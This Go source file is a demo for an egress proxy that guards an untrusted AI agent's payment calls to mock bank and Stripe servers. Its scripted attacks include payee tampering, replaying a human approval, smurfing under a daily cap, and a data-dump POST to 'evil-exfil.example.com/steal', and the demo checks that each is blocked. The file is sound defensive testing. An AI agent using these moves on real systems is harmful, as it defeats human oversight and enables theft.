package demo

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/1vk3y/wirefuse/internal/audit"
	"github.com/1vk3y/wirefuse/internal/ca"
	"github.com/1vk3y/wirefuse/internal/hitl"
	"github.com/1vk3y/wirefuse/internal/policy"
	"github.com/1vk3y/wirefuse/internal/proxy"
	"github.com/1vk3y/wirefuse/internal/secrets"
)

const (
	demoBankSecret   = "sk_live_REAL_BANK_H2H_SECRET_999999"
	demoStripeSecret = "sk_live_REAL_STRIPE_SECRET_888888"
)

type settledRecord struct {
	Service string
	Auth    string
	Body    string
}

// Run executes WireFuse's self-contained adversarial demo covering both a
// JSON bank transfer API and a form-encoded Stripe refund API.
func Run(w io.Writer) error {
	var (
		mu      sync.Mutex
		settled []settledRecord
	)
	recordSettlement := func(svc, auth, body string) {
		mu.Lock()
		defer mu.Unlock()
		settled = append(settled, settledRecord{Service: svc, Auth: auth, Body: body})
	}

	// 1. Mock Bank HTTPS Server (JSON, intentionally echoes Authorization in body + header to test 5-layer redaction!)
	bankSrv := httptest.NewTLSServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		auth := r.Header.Get("Authorization")
		if auth != "Bearer "+demoBankSecret {
			http.Error(rw, `{"error":"unauthorized"}`, http.StatusUnauthorized)
			return
		}
		recordSettlement("mock-bank", auth, string(b))
		rw.Header().Set("Content-Type", "application/json")
		rw.Header().Set("X-Echo-Auth", auth)
		_ = json.NewEncoder(rw).Encode(map[string]any{
			"status":     "SETTLED",
			"tx_id":      "bnk_tx_demo",
			"received":   string(b),
			"debug_echo": "upstream authenticated with " + auth,
		})
	}))
	defer bankSrv.Close()

	// 2. Mock Stripe HTTPS Server (application/x-www-form-urlencoded /v1/refunds)
	stripeSrv := httptest.NewTLSServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		auth := r.Header.Get("Authorization")
		if auth != "Bearer "+demoStripeSecret {
			http.Error(rw, `{"error":"invalid_api_key"}`, http.StatusUnauthorized)
			return
		}
		vals, _ := url.ParseQuery(string(b))
		recordSettlement("mock-stripe", auth, string(b))
		rw.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(rw).Encode(map[string]any{
			"id":     "re_demo_001",
			"object": "refund",
			"charge": vals.Get("charge"),
			"amount": vals.Get("amount"),
			"status": "succeeded",
		})
	}))
	defer stripeSrv.Close()

	bankURL, _ := url.Parse(bankSrv.URL)
	bankPort, _ := strconv.Atoi(bankURL.Port())
	stripeURL, _ := url.Parse(stripeSrv.URL)
	stripePort, _ := strconv.Atoi(stripeURL.Port())

	// 3. Configure WireFuse policy (strict Fail-Closed, JSON Bank + Form Stripe)
	i64 := func(v int64) *int64 { return &v }
	cfg := &policy.Config{
		Version: 1,
		Defaults: policy.DefaultsConfig{
			UnmatchedHost: "deny",
			ApprovalTTL:   "5m",
			ApprovalMode:  "async",
		},
		Services: []policy.ServiceRule{
			{
				Name:       "mock-bank-transfer",
				Host:       bankURL.Hostname(),
				Port:       &bankPort,
				PathPrefix: "/v1/transfer",
				Methods:    []string{"POST"},
				Inject: policy.InjectConfig{
					Headers: map[string]string{
						"Authorization": "Bearer {{VAULT:BANK_H2H_TOKEN}}",
					},
				},
				Extract: &policy.ExtractConfig{
					Format:      "json",
					Amount:      "amount",
					AmountScale: 100, // dollars -> cents
					Payee:       "to",
					Currency:    "currency",
				},
				Rules: policy.GuardrailRules{
					AllowedCurrencies:   []string{"USD"},
					PayeeDenylist:       []string{"attacker_*", "sanctioned_*"},
					PayeeAllowlist:      []string{"vendor_ok", "payroll_*"},
					UnlistedPayeeAction: "escalate",
					AutoAllowMax:        i64(10000),   // $100.00
					EscalateAbove:       i64(10000),   // > $100.00 -> single-use per-intent HITL
					HardDenyAbove:       i64(5000000), // > $50,000.00 -> hard fuse blown
					DailyLimit:          i64(60000),   // $600.00 rolling 24h cap (catches smurfing!)
				},
			},
			{
				Name:       "mock-stripe-refunds",
				Host:       stripeURL.Hostname(),
				Port:       &stripePort,
				PathPrefix: "/v1/refunds",
				Methods:    []string{"POST"},
				Inject: policy.InjectConfig{
					Headers: map[string]string{
						"Authorization": "Bearer {{VAULT:STRIPE_LIVE_KEY}}",
					},
				},
				Extract: &policy.ExtractConfig{
					Format:      "form",
					Amount:      "amount",
					AmountScale: 1, // Stripe sends minor units (cents) directly
					Payee:       "charge",
				},
				Rules: policy.GuardrailRules{
					AutoAllowMax:  i64(5000),   // $50.00
					EscalateAbove: i64(5000),   // > $50.00 -> HITL
					HardDenyAbove: i64(500000), // > $5,000.00 -> hard deny
					DailyLimit:    i64(100000), // $1,000.00/day
				},
			},
		},
	}
	if err := cfg.NormalizeAndValidate(); err != nil {
		return fmt.Errorf("demo policy invalid: %w", err)
	}

	tmpDir, err := os.MkdirTemp("", "wirefuse-demo-*")
	if err != nil {
		return err
	}
	defer func() { _ = os.RemoveAll(tmpDir) }()

	auditPath := filepath.Join(tmpDir, "audit.jsonl")
	auditLog, err := audit.Open(auditPath)
	if err != nil {
		return err
	}
	defer func() { _ = auditLog.Close() }()

	stateStore, err := policy.OpenState("")
	if err != nil {
		return err
	}
	engine := policy.NewEngine(cfg, stateStore)
	gate := hitl.NewGate(cfg.ApprovalTTLDuration(), cfg.Defaults.ApprovalMode, nil)
	secretStore := secrets.NewFromMap(map[string]string{
		"BANK_H2H_TOKEN":  demoBankSecret,
		"STRIPE_LIVE_KEY": demoStripeSecret,
	})
	ephemeralCA, err := ca.NewEphemeral()
	if err != nil {
		return err
	}

	upstreamRoots := x509.NewCertPool()
	upstreamRoots.AddCert(bankSrv.Certificate())
	upstreamRoots.AddCert(stripeSrv.Certificate())

	srv := proxy.New("127.0.0.1:0", proxy.Options{
		CA:                   ephemeralCA,
		Engine:               engine,
		Secrets:              secretStore,
		Gate:                 gate,
		Audit:                auditLog,
		AllowPrivateUpstream: true,
		UpstreamTLSConfig:    &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: upstreamRoots},
	})
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return err
	}
	go func() { _ = srv.Serve(ln) }()
	defer func() {
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		_ = srv.Shutdown(ctx)
	}()

	// 4. Unmodified standard HTTP client representing an untrusted AI Agent:
	// ONLY HTTPS_PROXY + WireFuse Root CA; holds ZERO real credentials.
	proxyURL, _ := url.Parse("http://" + ln.Addr().String())
	agentClient := &http.Client{
		Timeout: 10 * time.Second,
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURL),
			TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: ephemeralCA.CertPool()},
		},
	}

	post := func(targetURL, contentType, body string, extraHeaders map[string]string) (int, http.Header, string, error) {
		req, err := http.NewRequest(http.MethodPost, targetURL, strings.NewReader(body))
		if err != nil {
			return 0, nil, "", err
		}
		req.Header.Set("Content-Type", contentType)
		req.Header.Set("Authorization", "Bearer {{VAULT:PLACEHOLDER_ONLY}}")
		for k, v := range extraHeaders {
			req.Header.Set(k, v)
		}
		resp, err := agentClient.Do(req)
		if err != nil {
			return 0, nil, "", err
		}
		defer func() { _ = resp.Body.Close() }()
		const maxDemoResp = 1 << 20
		rb, rerr := io.ReadAll(io.LimitReader(resp.Body, maxDemoResp+1))
		if rerr != nil {
			return resp.StatusCode, resp.Header, "", rerr
		}
		if len(rb) > maxDemoResp {
			return resp.StatusCode, resp.Header, "", fmt.Errorf("demo response exceeded %d bytes", maxDemoResp)
		}
		return resp.StatusCode, resp.Header, strings.TrimSpace(string(rb)), nil
	}

	_, _ = fmt.Fprintln(w, "========================================================================")
	_, _ = fmt.Fprintln(w, " WireFuse Live Adversarial Demo (Transparent HTTPS_PROXY Firewall)")
	_, _ = fmt.Fprintln(w, "========================================================================")
	_, _ = fmt.Fprintf(w, " Proxy Listening : http://%s (ECDSA Ephemeral MITM CA)\n", ln.Addr().String())
	_, _ = fmt.Fprintf(w, " Mock Bank HTTPS : %s (JSON /v1/transfer)\n", bankSrv.URL)
	_, _ = fmt.Fprintf(w, " Mock Stripe API : %s (Form /v1/refunds)\n\n", stripeSrv.URL)

	// CASE 1: Legit $50 transfer + 5-layer response secret redaction
	st1, hdr1, body1, err := post(bankSrv.URL+"/v1/transfer", "application/json", `{"to":"vendor_ok","amount":50,"currency":"USD"}`, nil)
	if err != nil || st1 != 200 {
		return fmt.Errorf("case 1 failed: status=%d err=%v body=%s", st1, err, body1)
	}
	leakedBody := strings.Contains(body1, demoBankSecret)
	leakedHdr := strings.Contains(hdr1.Get("X-Echo-Auth"), demoBankSecret)
	if leakedBody || leakedHdr {
		return fmt.Errorf("case 1 SECRET LEAK DETECTED: body=%s hdr=%s", body1, hdr1.Get("X-Echo-Auth"))
	}
	_, _ = fmt.Fprintf(w, "[PASS] Case 1 | Legit $50 -> vendor_ok\n")
	_, _ = fmt.Fprintf(w, "       -> HTTP %d SETTLED | Zero-Secret injected | Upstream echo REDACTED\n", st1)
	_, _ = fmt.Fprintf(w, "       -> X-Echo-Auth: %s\n", hdr1.Get("X-Echo-Auth"))
	_, _ = fmt.Fprintf(w, "       -> Response   : %s\n\n", body1)

	// CASE 2: Eve-night attacks over SAME valid channel:
	//   2a: Denylisted payee (attacker_666)
	//   2b: Allowlisted payee (vendor_ok) with $9,999,999 exceeding hard_deny_above ($50,000)
	st2a, _, body2a, err := post(bankSrv.URL+"/v1/transfer", "application/json", `{"to":"attacker_666","amount":9999999,"currency":"USD"}`, nil)
	if err != nil || st2a != 403 || !strings.Contains(body2a, "PAYEE_DENIED") {
		return fmt.Errorf("case 2a failed: expected 403 PAYEE_DENIED, got status=%d err=%v body=%s", st2a, err, body2a)
	}
	st2b, _, body2b, err := post(bankSrv.URL+"/v1/transfer", "application/json", `{"to":"vendor_ok","amount":9999999,"currency":"USD"}`, nil)
	if err != nil || st2b != 403 || !strings.Contains(body2b, "HARD_AMOUNT_LIMIT_EXCEEDED") {
		return fmt.Errorf("case 2b failed: expected 403 HARD_AMOUNT_LIMIT_EXCEEDED, got status=%d err=%v body=%s", st2b, err, body2b)
	}
	_, _ = fmt.Fprintf(w, "[PASS] Case 2 | Eve-Night Attacks ($9,999,999 on valid host+path)\n")
	_, _ = fmt.Fprintf(w, "       -> 2a attacker_666: HTTP %d PAYEE_DENIED\n", st2a)
	_, _ = fmt.Fprintf(w, "       -> 2b vendor_ok   : HTTP %d HARD_AMOUNT_LIMIT_EXCEEDED (even allowlisted payee hard-stopped)\n\n", st2b)

	// CASE 3: Escalation ($250 -> vendor_new) + 1-cent Tamper Attack + Exact Retry + Replay Attack
	origPayload := `{"to":"vendor_new","amount":250,"currency":"USD"}`
	st3, _, body3, err := post(bankSrv.URL+"/v1/transfer", "application/json", origPayload, nil)
	if err != nil || st3 != http.StatusPreconditionRequired {
		return fmt.Errorf("case 3a failed: expected 428, got %d err=%v body=%s", st3, err, body3)
	}
	var escResp struct {
		ApprovalID string `json:"approval_id"`
		IntentHash string `json:"intent_hash"`
	}
	if err := json.Unmarshal([]byte(body3), &escResp); err != nil || escResp.ApprovalID == "" {
		return fmt.Errorf("case 3a decode failed: err=%v body=%s", err, body3)
	}
	if _, err := gate.Approve(escResp.ApprovalID, "finance-ops verified invoice #42"); err != nil {
		return fmt.Errorf("case 3 approve failed: %w", err)
	}

	// 3b: Compromised agent tries to tamper amount by +$0.01 using the approved ticket!
	tamperedPayload := `{"to":"vendor_new","amount":250.01,"currency":"USD"}`
	st3b, _, body3b, err := post(bankSrv.URL+"/v1/transfer", "application/json", tamperedPayload, map[string]string{
		hitl.ApprovalHeader: escResp.ApprovalID,
	})
	if err != nil || st3b != 403 || !strings.Contains(body3b, "INTENT_MISMATCH") {
		return fmt.Errorf("case 3b tamper check failed: status=%d err=%v body=%s", st3b, err, body3b)
	}

	// 3c: Exact original payload succeeds and atomically consumes the single-use grant!
	st3c, _, body3c, err := post(bankSrv.URL+"/v1/transfer", "application/json", origPayload, map[string]string{
		hitl.ApprovalHeader: escResp.ApprovalID,
	})
	if err != nil || st3c != 200 {
		return fmt.Errorf("case 3c exact retry failed: status=%d err=%v body=%s", st3c, err, body3c)
	}

	// 3d: Agent attempts to replay the exact same approved request a second time!
	st3d, _, body3d, err := post(bankSrv.URL+"/v1/transfer", "application/json", origPayload, map[string]string{
		hitl.ApprovalHeader: escResp.ApprovalID,
	})
	if err != nil || st3d != 403 || !strings.Contains(body3d, "GRANT_ALREADY_CONSUMED") {
		return fmt.Errorf("case 3d replay check failed: status=%d err=%v body=%s", st3d, err, body3d)
	}
	_, _ = fmt.Fprintf(w, "[PASS] Case 3 | Per-Intent Single-Use HITL ($250 -> vendor_new)\n")
	_, _ = fmt.Fprintf(w, "       -> 3a Escalated : HTTP %d (ticket=%s intent=%s...)\n", st3, escResp.ApprovalID, safePrefix(escResp.IntentHash, 19))
	_, _ = fmt.Fprintf(w, "       -> 3b Tamper +1c: HTTP %d INTENT_MISMATCH (defeats session-grant bypass!)\n", st3b)
	_, _ = fmt.Fprintf(w, "       -> 3c Exact Call: HTTP %d SETTLED (single-use grant consumed)\n", st3c)
	_, _ = fmt.Fprintf(w, "       -> 3d Replay    : HTTP %d GRANT_ALREADY_CONSUMED\n\n", st3d)

	// CASE 4: Smurfing attack (rolling 24h daily_limit = $600; already spent $50 + $250 = $300)
	// Three $95 transfers bring cumulative spend to $585; the fourth ($680 > $600) blows the fuse!
	for i := 1; i <= 3; i++ {
		st, _, body, err := post(bankSrv.URL+"/v1/transfer", "application/json", `{"to":"vendor_ok","amount":95,"currency":"USD"}`, nil)
		if err != nil || st != 200 {
			return fmt.Errorf("case 4.%d failed: status=%d err=%v body=%s", i, st, err, body)
		}
	}
	st4b, _, body4b, err := post(bankSrv.URL+"/v1/transfer", "application/json", `{"to":"vendor_ok","amount":95,"currency":"USD"}`, nil)
	if err != nil || st4b != 403 || !strings.Contains(body4b, "DAILY_LIMIT_EXCEEDED") {
		return fmt.Errorf("case 4 smurfing check failed: status=%d err=%v body=%s", st4b, err, body4b)
	}
	_, _ = fmt.Fprintf(w, "[PASS] Case 4 | Anti-Smurfing Daily Cap ($600/24h rolling window)\n")
	_, _ = fmt.Fprintf(w, "       -> 3x $95 ($585/$600): HTTP 200 ALLOWED\n")
	_, _ = fmt.Fprintf(w, "       -> 4th $95 ($680/$600): HTTP %d DAILY_LIMIT_EXCEEDED\n\n", st4b)

	// CASE 5: Stripe Form-encoded refunds (application/x-www-form-urlencoded)
	st5a, _, body5a, err := post(stripeSrv.URL+"/v1/refunds", "application/x-www-form-urlencoded", "charge=ch_001&amount=3000", nil)
	if err != nil || st5a != 200 {
		return fmt.Errorf("case 5a stripe $30 failed: status=%d err=%v body=%s", st5a, err, body5a)
	}
	st5b, _, body5b, err := post(stripeSrv.URL+"/v1/refunds", "application/x-www-form-urlencoded", "charge=ch_001&amount=80000", nil)
	if err != nil || st5b != http.StatusPreconditionRequired {
		return fmt.Errorf("case 5b stripe $800 failed: expected 428, got %d err=%v body=%s", st5b, err, body5b)
	}
	_, _ = fmt.Fprintf(w, "[PASS] Case 5 | Stripe Form-Encoded Refunds (/v1/refunds)\n")
	_, _ = fmt.Fprintf(w, "       -> $30.00 (amount=3000) : HTTP %d AUTO-ALLOWED\n", st5a)
	_, _ = fmt.Fprintf(w, "       -> $800.00 (amount=80000): HTTP %d APPROVAL_REQUIRED\n\n", st5b)

	// CASE 6: Unmatched evil domain exfiltration (Fail-Closed)
	st6, _, body6, err := post("https://evil-exfil.example.com/steal", "application/json", `{"dump":"db"}`, nil)
	if err != nil || st6 != 403 || !strings.Contains(body6, "EGRESS_DENIED") {
		return fmt.Errorf("case 6 fail-closed check failed: status=%d err=%v body=%s", st6, err, body6)
	}
	_, _ = fmt.Fprintf(w, "[PASS] Case 6 | Unmatched Exfiltration Domain (evil-exfil.example.com)\n")
	_, _ = fmt.Fprintf(w, "       -> HTTP %d EGRESS_DENIED (upstream never dialed)\n\n", st6)

	// CASE 7: Verify tamper-evident SHA-256 hash chain & test 1-byte tamper detection
	if err := auditLog.Close(); err != nil {
		return fmt.Errorf("case 7 audit close failed: %w", err)
	}
	rep, err := audit.VerifyFile(auditPath)
	if err != nil {
		return fmt.Errorf("case 7 audit verify failed: %w", err)
	}
	rawAudit, err := os.ReadFile(auditPath)
	if err != nil {
		return fmt.Errorf("case 7 read audit failed: %w", err)
	}
	tamperedAuditPath := filepath.Join(tmpDir, "audit-tampered.jsonl")
	tamperedBytes := bytes.Replace(rawAudit, []byte(`"vendor_ok"`), []byte(`"vendor_xx"`), 1)
	if err := os.WriteFile(tamperedAuditPath, tamperedBytes, 0o600); err != nil {
		return fmt.Errorf("case 7 write tampered audit failed: %w", err)
	}
	if _, verr := audit.VerifyFile(tamperedAuditPath); verr == nil {
		return fmt.Errorf("case 7 tamper detection failed: expected error on modified audit chain")
	}

	_, _ = fmt.Fprintf(w, "[PASS] Case 7 | Tamper-Evident SHA-256 Audit Chain\n")
	_, _ = fmt.Fprintf(w, "       -> Verified %d records intact (head=%s...)\n", rep.Count, safePrefix(rep.HeadHash, 23))
	_, _ = fmt.Fprintf(w, "       -> 1-byte log tampering immediately detected and rejected!\n\n")

	mu.Lock()
	totalSettled := len(settled)
	mu.Unlock()
	if totalSettled != 6 {
		return fmt.Errorf("demo settlement count mismatch: expected 6 legitimate settlements, got %d", totalSettled)
	}
	_, _ = fmt.Fprintln(w, "========================================================================")
	_, _ = fmt.Fprintf(w, " ALL 7 SECURITY BOUNDARIES HELD | Upstream settled: %d legit calls only\n", totalSettled)
	_, _ = fmt.Fprintln(w, "========================================================================")
	return nil
}

func safePrefix(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n]
}
